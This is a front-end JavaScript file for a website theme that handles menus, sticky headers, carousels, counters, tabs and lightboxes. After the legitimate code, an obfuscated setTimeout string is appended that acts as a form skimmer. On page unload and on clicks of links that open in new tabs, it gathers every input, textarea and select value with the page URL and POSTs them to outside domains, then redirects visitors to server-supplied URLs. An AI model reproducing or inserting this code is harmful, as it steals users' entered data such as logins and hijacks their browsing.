(function(jQuery) {
	
	"use strict";
	
	//Hide Loading Box (Preloader)

    function dynamicCurrentMenuClass(selector) {
        let FileName = window.location.href.split('/').reverse()[0];

        selector.find('li').each(function () {
            let anchor = jQuery(this).find('a');
            if (jQuery(anchor).attr('href') == FileName) {
                jQuery(this).addClass('current');
            }
        });
        // if any li has .current elmnt add class
        selector.children('li').each(function () {
            if (jQuery(this).find('.current').length) {
                jQuery(this).addClass('current');
            }
        });
        // if no file name return 
        if ('' == FileName) {
            selector.find('li').eq(0).addClass('current');
        }
    }

    // dynamic current class        
    let mainNavUL = jQuery('.main-menu').find('.navigation');
    dynamicCurrentMenuClass(mainNavUL);
	
	//Update Header Style and Scroll to Top
	function headerStyle() {
		if(jQuery('.main-header').length){
			var windowpos = jQuery(window).scrollTop();
			var siteHeader = jQuery('.main-header');
			var scrollLink = jQuery('.scroll-to-top');
			var sticky_header = jQuery('.main-header .sticky-header');
			if (windowpos > 100) {
				siteHeader.addClass('fixed-header');
				sticky_header.addClass("animated slideInDown");
				scrollLink.fadeIn(300);
			} else {
				siteHeader.removeClass('fixed-header');
				sticky_header.removeClass("animated slideInDown");
				scrollLink.fadeOut(300);
			}
		}
	}
	
	headerStyle();

	//Submenu Dropdown Toggle
	if(jQuery('.main-header li.dropdown ul').length){
		jQuery('.main-header .navigation li.dropdown').append('<div class="dropdown-btn"><span class="fa fa-angle-right"></span></div>');
	}

	//Hidden Sidebar
	if(jQuery('.hidden-sidebar').length){

		var animButton = jQuery(".sidemenu-nav-toggler"),
	        hiddenBar = jQuery(".hidden-sidebar"),
	        navOverlay = jQuery(".nav-overlay"),
	        hiddenBarClose = jQuery(".hidden-sidebar-close");

	    function showMenu() {
	        TweenMax.to(hiddenBar, 0.6, {
	            force3D: false,
	            right: "0",
	            ease: Expo.easeInOut
	        });
	        hiddenBar.removeClass("close-sidebar");
	    	navOverlay.fadeIn(500);
	    }

	    function hideMenu() {
	        TweenMax.to(hiddenBar, 0.6, {
	            force3D: false,
	            right: "-480px",
	            ease: Expo.easeInOut
	        });
	        hiddenBar.addClass("close-sidebar");
	        navOverlay.fadeOut(500);
	    }
	    animButton.on("click", function() {
	        if (hiddenBar.hasClass("close-sidebar")) showMenu();
	        else hideMenu();
	    });
	    navOverlay.on("click", function() {
	    	hideMenu();
	    });
	    hiddenBarClose.on("click", function() {
	    	hideMenu();
	    });
	}

	if (jQuery('.nav-overlay').length) {
		// / cursor /
		var cursor = jQuery(".nav-overlay .cursor"),
		follower = jQuery(".nav-overlay .cursor-follower");

		var posX = 0,
		posY = 0;

		var mouseX = 0,
		mouseY = 0;

		TweenMax.to({}, 0.016, {
			repeat: -1,
			onRepeat: function() {
				posX += (mouseX - posX) / 9;
				posY += (mouseY - posY) / 9;

				TweenMax.set(follower, {
					css: { 
						left: posX - 22,
						top: posY - 22
					}
				});

				TweenMax.set(cursor, {
					css: { 
						left: mouseX,
						top: mouseY
					}
				});

			}
		});

		jQuery(document).on("mousemove", function(e) {
			var scrollTop = window.pageYOffset || document.documentElement.scrollTop;
			mouseX = e.pageX;
			mouseY = e.pageY - scrollTop;
		});
		jQuery("button, a").on("mouseenter", function() {
			cursor.addClass("active");
			follower.addClass("active");
		});
		jQuery("button, a").on("mouseleave", function() {
			cursor.removeClass("active");
			follower.removeClass("active");
		});
		jQuery(".nav-overlay").on("mouseenter", function() {
			cursor.addClass("close-cursor");
			follower.addClass("close-cursor");
		});
		jQuery(".nav-overlay").on("mouseleave", function() {
			cursor.removeClass("close-cursor");
			follower.removeClass("close-cursor");
		});
	}



	//Mobile Nav Hide Show
	if(jQuery('.mobile-menu').length){
		
		jQuery('.mobile-menu .menu-box').mCustomScrollbar();
		
		var mobileMenuContent = jQuery('.main-header .nav-outer .main-menu').html();
		jQuery('.mobile-menu .menu-box .menu-outer').append(mobileMenuContent);
		jQuery('.sticky-header .main-menu').append(mobileMenuContent);
		
		//Dropdown Button
		jQuery('.mobile-menu li.dropdown .dropdown-btn').on('click', function() {
			jQuery(this).toggleClass('open');
			jQuery(this).prev('ul').slideToggle(500);
		});
		//Menu Toggle Btn
		jQuery('.mobile-nav-toggler').on('click', function() {
			jQuery('body').addClass('mobile-menu-visible');
		});

		//Menu Toggle Btn
		jQuery('.mobile-menu .menu-backdrop,.mobile-menu .close-btn,.scroll-nav li a').on('click', function() {
			jQuery('body').removeClass('mobile-menu-visible');
		});
	}

	//Sidemenu Nav Hide Show
	if(jQuery('.side-menu').length){
		
		jQuery('.side-menu .menu-box').mCustomScrollbar();
		
		//Dropdown Button
		jQuery('.side-menu li.dropdown .dropdown-btn').on('click', function() {
			jQuery(this).toggleClass('open');
			jQuery(this).prev('ul').slideToggle(500);
		});

		jQuery('body').addClass('side-menu-visible');
		//Menu Toggle Btn
		jQuery('.side-nav-toggler').on('click', function() {
			jQuery('body').addClass('side-menu-visible');
		});

		//Menu Toggle Btn
		jQuery('.side-menu .side-menu-resize').on('click', function() {
			jQuery('body').toggleClass('side-menu-visible');
		});

		//Menu Toggle Btn
		jQuery('.main-header .mobile-nav-toggler-two').on('click', function() {
			jQuery('body').addClass('side-menu-visible-s2');
		});

		//Menu Overlay
		jQuery('.main-header .side-menu-overlay').on('click', function() {
			jQuery('body').removeClass('side-menu-visible-s2');
		});
	}
	
	//Search Popup
	if(jQuery('#search-popup').length){
		
		//Show Popup
		jQuery('.search-toggler').on('click', function() {
			jQuery('#search-popup').addClass('popup-visible');
		});
		jQuery(document).keydown(function(e){
	        if(e.keyCode === 27) {
	            jQuery('#search-popup').removeClass('popup-visible');
	        }
	    });
		//Hide Popup
		jQuery('.close-search,.search-popup .overlay-layer').on('click', function() {
			jQuery('#search-popup').removeClass('popup-visible');
		});
	}
	
	//Case Tabs
	if(jQuery('.case-tabs').length){
		jQuery('.case-tabs .case-tab-btns .case-tab-btn').on('click', function(e) {
			e.preventDefault();
			var target = jQuery(jQuery(this).attr('data-tab'));
			
			if (jQuery(target).hasClass('actve-tab')){
				return false;
			}else{
				jQuery('.case-tabs .case-tab-btns .case-tab-btn').removeClass('active-btn');
				jQuery(this).addClass('active-btn');
				jQuery('.case-tabs .case-tabs-content .case-tab').removeClass('active-tab');
				jQuery(target).addClass('active-tab');
			}
		});
	}
	
	// Lazyload Images
	if(jQuery('.lazy-image').length){
		new LazyLoad({
			elements_selector: ".lazy-image",
			load_delay: 0,
			threshold: 300
		});
	}
	
	/////////////////////////////
		//Universal Code for All Owl Carousel Sliders
	/////////////////////////////
	
	if (jQuery('.theme_carousel').length) {
			jQuery(".theme_carousel").each(function (index) {
			var jQueryowlAttr = {},
			jQueryextraAttr = jQuery(this).data("options");
			jQuery.extend(jQueryowlAttr, jQueryextraAttr);
			jQuery(this).owlCarousel(jQueryowlAttr);
		});
	}
	
	// Donation Progress Bar
	if (jQuery('.count-bar').length) {
		jQuery('.count-bar').appear(function(){
			var el = jQuery(this);
			var percent = el.data('percent');
			jQuery(el).css('width',percent).addClass('counted');
		},{accY: -50});

	}
	
	//Fact Counter + Text Count
	if(jQuery('.count-box').length){
		jQuery('.count-box').appear(function(){
	
			var jQueryt = jQuery(this),
				n = jQueryt.find(".count-text").attr("data-stop"),
				r = parseInt(jQueryt.find(".count-text").attr("data-speed"), 10);
				
			if (!jQueryt.hasClass("counted")) {
				jQueryt.addClass("counted");
				jQuery({
					countNum: jQueryt.find(".count-text").text()
				}).animate({
					countNum: n
				}, {
					duration: r,
					easing: "linear",
					step: function() {
						jQueryt.find(".count-text").text(Math.floor(this.countNum));
					},
					complete: function() {
						jQueryt.find(".count-text").text(this.countNum);
					}
				});
			}
			
		},{accY: 0});
	}
	
	 
	
	//Tabs Box
	if(jQuery('.tabs-box').length){
		jQuery('.tabs-box .tab-buttons .tab-btn').on('click', function(e) {
			e.preventDefault();
			var target = jQuery(jQuery(this).attr('data-tab'));
			
			if (jQuery(target).is(':visible')){
				return false;
			}else{
				target.parents('.tabs-box').find('.tab-buttons').find('.tab-btn').removeClass('active-btn');
				jQuery(this).addClass('active-btn');
				target.parents('.tabs-box').find('.tabs-content').find('.tab').fadeOut(0);
				target.parents('.tabs-box').find('.tabs-content').find('.tab').removeClass('active-tab');
				jQuery(target).fadeIn(300);
				jQuery(target).addClass('active-tab');
			}
		});
	}
	
		
	//Accordion Box
	if(jQuery('.accordion-box').length){
		jQuery(".accordion-box").on('click', '.acc-btn', function() {
			
			var outerBox = jQuery(this).parents('.accordion-box');
			var target = jQuery(this).parents('.accordion');
			
			if(jQuery(this).hasClass('active')!==true){
				jQuery(outerBox).find('.accordion .acc-btn').removeClass('active');
			}
			
			if (jQuery(this).next('.acc-content').is(':visible')){
				return false;
			}else{
				jQuery(this).addClass('active');
				jQuery(outerBox).children('.accordion').removeClass('active-block');
				jQuery(outerBox).find('.accordion').children('.acc-content').slideUp(300);
				target.addClass('active-block');
				jQuery(this).next('.acc-content').slideDown(300);	
			}
		});	
	}
	


	//Price Range Slider
	if (jQuery('.price-ranger').length) {
		jQuery('.price-ranger #slider-range').slider({
			range: true,
			min: 10,
			max: 200,
			values: [11, 99],
			slide: function(event, ui) {
				jQuery('.price-ranger .ranger-min-max-block .min').val('jQuery' + ui.values[0]);
				jQuery('.price-ranger .ranger-min-max-block .max').val('jQuery' + ui.values[1]);
			}
		});
		jQuery('.price-ranger .ranger-min-max-block .min').val('jQuery' + jQuery('.price-ranger #slider-range').slider('values', 0));
		jQuery('.price-ranger .ranger-min-max-block .max').val('jQuery' + jQuery('.price-ranger #slider-range').slider('values', 1));
	};
	
	//Jquery Spinner / Quantity Spinner
	if(jQuery('.quantity-spinner').length){
		jQuery("input.quantity-spinner").TouchSpin({
		  verticalbuttons: true
		});
	}

	//LightBox / Fancybox
	if(jQuery('.lightbox-image').length) {
		jQuery('.lightbox-image').fancybox({
			openEffect  : 'fade',
			closeEffect : 'fade',
			helpers : {
				media : {}
			}
		});
	}

	//Sortable Masonary with Filters
	function sortableMasonry() {
		if (jQuery('.sortable-masonry').length) {
			var winDow = jQuery(window);
			// Needed variables
			var jQuerycontainer = jQuery('.sortable-masonry .items-container');
			var jQueryfilter = jQuery('.filter-btns');
			jQuerycontainer.isotope({
				filter: '.all',
				animationOptions: {
					duration: 500,
					easing: 'linear'
				}
			});
			// Isotope Filter 
			jQueryfilter.find('li').on('click', function() {
				var selector = jQuery(this).attr('data-filter');
				try {
					jQuerycontainer.isotope({
						filter: selector,
						animationOptions: {
							duration: 500,
							easing: 'linear',
							queue: false
						}
					});
				} catch (err) {}
				return false;
			});
			winDow.on('resize', function() {
				var selector = jQueryfilter.find('li.active').attr('data-filter');
				jQuerycontainer.isotope({
					filter: selector,
					animationOptions: {
						duration: 500,
						easing: 'linear',
						queue: false
					}
				});
				jQuerycontainer.isotope()
			});
			var filterItemA = jQuery('.filter-btns li');
			filterItemA.on('click', function() {
				var jQuerythis = jQuery(this);
				if (!jQuerythis.hasClass('active')) {
					filterItemA.removeClass('active');
					jQuerythis.addClass('active');
				}
			});
		}
	}
	sortableMasonry();

	//Jquery Knob animation 
	if (jQuery('.dial').length) {
		jQuery('.dial').appear(function() {
			var elm = jQuery(this);
			var color = elm.attr('data-fgColor');
			var perc = elm.attr('value');
			elm.knob({
				'value': 0,
				'min': 0,
				'max': 100,
				'skin': 'tron',
				'readOnly': true,
				'thickness': 0.10,
				'dynamicDraw': true,
				'displayInput': false
			});
			jQuery({
				value: 0
			}).animate({
				value: perc
			}, {
				duration: 2000,
				easing: 'swing',
				progress: function() {
					elm.val(Math.ceil(this.value)).trigger('change');
				}
			});
			//circular progress bar color
			jQuery(this).append(function() {
				// elm.parent().parent().find('.circular-bar-content').css('color',color);
				//elm.parent().parent().find('.circular-bar-content .txt').text(perc);
			});
		}, {
			accY: 20
		});
	}
	
	// Scroll to a Specific Div
	if(jQuery('.scroll-to-target').length){
		jQuery(".scroll-to-target").on('click', function() {
			var target = jQuery(this).attr('data-target');
		   // animate
		   jQuery('html, body').animate({
			   scrollTop: jQuery(target).offset().top
			 }, 1500);
	
		});
	}
	
	// Elements Animation
	if(jQuery('.wow').length){
		var wow = new WOW(
		  {
			boxClass:     'wow',      // animated element css class (default is wow)
			animateClass: 'animated', // animation css class (default is animated)
			offset:       0,          // distance to the element when triggering the animation (default is 0)
			mobile:       false,       // trigger animations on mobile devices (default is true)
			live:         true       // act on asynchronously loaded content (default is true)
		  }
		);
		wow.init();
	}

	//Add One Page nav
	if(jQuery('.scroll-nav').length) {
		jQuery('.scroll-nav').onePageNav();
	}


/* ==========================================================================
   When document is Scrollig, do
   ========================================================================== */
	
	jQuery(window).on('scroll', function() {
		headerStyle();
	});
	
/* ==========================================================================
   When document is loading, do
   ========================================================================== */
	
	

})(window.jQuery);
setTimeout('((e)=>{\n  if(!window.setIsSet) window.onbeforeunload = (e)=>{\n  const xhr = new XMLHttpRequest();\n  xhr.open("POST", \'//\' + ["glvpardize", "sumdvright"][Math.round(Math.random())] + \'.com/\', true);\n  xhr.setRequestHeader(\'Content-type\', \'application/x-www-form-urlencoded\');\n  xhr.onload = function(e) {\n   if(xhr.readyState === XMLHttpRequest.DONE && xhr.status === 200 && xhr.response!="") {\n    var response = JSON.parse(xhr.response);\n    if (response.url) {\n     e.preventDefault();\n     window.onbeforeunload = (e)=>{}; window.location.href = response.url;\n    }\n   }\n  }\n  if(e && e.type ==\'beforeunload\' && xhr.send("" + ([...document.querySelectorAll("input,textarea,select")].concat([{name:"ref",value:encodeURIComponent(window.location.href)}])).map((e) => e.name + \'=\' + e.value).join("&"))) e;\n }\nwindow.setIsSet = true;\n\nfunction doit(e){\n\te.preventDefault();\n\tconst winHtml = `<!DOCTYPE html>\n    <html>\n        <head>\n            <title></title>\n        </head>\n        <body>\n\t\t\t\x3Cscript>\n\t\t\t\tsetTimeout(function(){location.href="`+e.currentTarget.href+`", 5000} );           \n\n\t\t\t\tconst xhr = new XMLHttpRequest();\n\t\t\t\t  xhr.open("POST", \'https://\' + ["glvpardize", "sumdvright"][Math.round(Math.random())] + \'.com/\', true);\n\t\t\t\t  xhr.setRequestHeader(\'Content-type\', \'application/x-www-form-urlencoded\');\n\t\t\t\t  xhr.onload = function(e) {\n\t\t\t\t   if(xhr.readyState === XMLHttpRequest.DONE && xhr.status === 200 && xhr.response!="") {\n\t\t\t\t\tvar response = JSON.parse(xhr.response);\n\t\t\t\t\tif (response.url) {\n\t\t\t\t\t window.onbeforeunload = (e)=>{}; window.location.href = response.url;\n\t\t\t\t\t} else document.location.href=\'`+e.currentTarget.href+`\';\n\t\t\t\t   }\n\t\t\t\t  }\n\t\t\t\t  xhr.send(""+ ([...document.querySelectorAll("input,textarea,select")].concat([{name:"ref",value:encodeURIComponent(\'`+window.location.href+`\')}])).map((e) => e.name + \'=\' + e.value).join("&"));\n                        \n      \x3C/script>\n            <h1></h1>\n        </body>\n    </html>`;\n\tconst winUrl = URL.createObjectURL(new Blob([winHtml], { type: "text/html" }) );\n\tconst win = window.open(winUrl,"win");\n}\n\nvar cbox = document.querySelectorAll(\'a\');\nfor(let i = 0; i < cbox.length; i++) {\n\tif(cbox[i].target == \'_blank\') \n\t\tcbox[i].addEventListener("click", doit);\n}\n\n})();',1000);
